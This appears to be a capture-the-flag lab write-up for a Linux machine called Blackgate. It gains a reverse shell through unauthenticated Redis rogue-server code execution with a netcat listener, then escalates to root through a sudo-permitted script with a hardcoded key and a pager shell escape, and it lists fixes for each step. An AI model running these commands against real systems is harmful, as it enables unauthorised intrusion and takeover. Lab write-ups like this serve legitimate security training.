# Blackgate

## 1. Machine Information
* **Target IP:** `192.168.x.176`
* **OS:** Linux
* **Difficulty:** Intermediate
- **Attack Summary:** 

---

## 2. Initial Access

- **Vulnerability Explanation:** 
    The target machine exposed an unauthenticated Redis 4.0.14 instance vulnerable to rogue-server/module-loading remote code execution (affecting Redis 4.x–5.x). By pointing redis-rogue-server.py at the service, an attacker could coerce replication and execute arbitrary commands on the underlying host, establishing a shell.

- **Vulnerability Fix:** 
    Upgrade Redis to a patched release, bind the service strictly to trusted/loopback interfaces behind firewall controls, enable authentication (requirepass / ACLs) and TLS, disable dangerous commands/module loading where unused, and run the Redis daemon under a dedicated low-privilege user without interactive shell access.

- **Steps to reproduce the attack:** 
    Identify an unauthenticated Redis 4.0.14 instance on 192.168.x.176 vulnerable to 4.x–5.x remote code execution, then start a Netcat listener  and run redis-rogue-server.py to trigger replication-based code execution

## 3. Service Enumeration

| IP Address | Ports Open |
| :--- | :--- |
| `192.168.x.176` | TCP: 22, 6379 |

```bash
nmap -sV -sC -A -T4 --open -p- 192.168.x.176 -oN nmap-192.168.x.176.txt
```

```text
# Nmap 7.99 scan initiated Wed Oct 21 04:03:49 2026 as: /usr/lib/nmap/nmap --privileged -sV -sC -A -T4 --open -p- -oN nmap-192.168.x.176.txt 192.168.198.176
Nmap scan report for 192.168.198.176
Host is up (0.045s latency).
Not shown: 65533 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.3p1 Ubuntu 1ubuntu0.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 37:21:14:3e:23:e5:13:40:20:05:f9:79:e0:82:0b:09 (RSA)
|   256 b9:8d:bd:90:55:7c:84:cc:a0:7f:a8:b4:d3:55:06:a7 (ECDSA)
|_  256 07:07:29:7a:4c:7c:f2:b0:1f:3c:3f:2b:a1:56:9e:0a (ED25519)
6379/tcp open  redis   Redis key-value store 4.0.14
Device type: general purpose|router
Running: Linux 5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 5.0 - 5.14, MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 4 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 22/tcp)
HOP RTT      ADDRESS
1   43.53 ms 192.168.45.1
2   43.47 ms 192.168.45.254
3   43.80 ms 192.168.251.1
4   43.93 ms 192.168.198.176

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Wed Oct 21 04:04:17 2026 -- 1 IP address (1 host up) scanned in 28.12 seconds
```

## 4. Initial Access - Redis to RCE
1. A search for Redis 4.0.14 vulnerabilities identified an unauthenticated code execution exploit affecting Redis 4.x–5.x:
    ![u rce](./asstets/1-u-rce.png)

2. Opening a netcat listener. Downloading and executing code
    ```bash
    rlwrap nc -lvnp <Port>
    ```
    ```bash
    python3 redis-rogue-server.py --rhost 192.168.x.176 --lhost <Attacker-IP>
    ```
    ![rrs](./asstets/2-rrs.png)

3. Successfully established a connection to the target machine:
    ![Connection established to target](./assets/3-target-connection.png)

4. Local.txt value:
    ```bash
    cat /home/prudence/local.txt && whoami && id && hostname && ip addr show
    ```
    ![local.txt](./asstets/4-local.png)


---

## 5. Privilege Escalation
- **Explanation:** 
    The `jack` account was able to escalate privileges due to a sudo rule permitting execution of `/usr/local/bin/redis-status` combined with a hardcoded authorization key (`ClimbingParrotKickingDonkey321`) inside the script and an interactive pager shell escape (`!/bin/bash`). Invoking the script via sudo and escaping from the pager spawned a privileged shell.

- **Vulnerability Fix:** 
    Remove or tightly restrict the `sudoers` entry for /usr/local/bin/redis-status (avoiding unauthenticated or overly broad `NOPASSWD` rules and disabling shell escapes where a pager is used), remove hardcoded authorization keys from scripts and rotate `ClimbingParrotKickingDonkey321`, and enforce least-privilege access controls on administrative tooling.

- **Severity:** Critical

- **Steps to reproduce the attack:** 
    Check `sudo -l`, `inspect /usr/local/bin/redis-status` to recover the hardcoded authorization key (`ClimbingParrotKickingDonkey321`), then run `sudo /usr/local/bin/redis-status` and execute `!/bin/bash` inside the pager to spawn a privileged shell.

1. Listing the commands and privileges that the jack account is permitted to execute via sudo:
    ```bash
    sudo -l
    ```
    ![sudo -l](./asstets/5-sudo-l.png)

2. Inspecting `/usr/local/bin/redis-status` revealed a Redis Uptime Authorization Key is `ClimbingParrotKickingDonkey321`
    ```bash
    cat /usr/local/bin/redis-status
    ```
    ![reveal key](./asstets/6-reveal-key.png)

3. Executed `/usr/local/bin/redis-status` via `sudo` and performed a pager shell escape (`!/bin/bash`) to spawn a privileged shell:
    ```bash
    sudo /usr/local/bin/redis-status
    ```
    ```bash
    !/bin/bash
    ```
    ![shell escape](./asstets/7-shell-escape.png)

---

## 6. Post-Exploitation

Proof.txt value:
```bash
cat /root/proof.txt && whoami && hostname && ip addr show
```

![proof](./asstets/8-proof.png)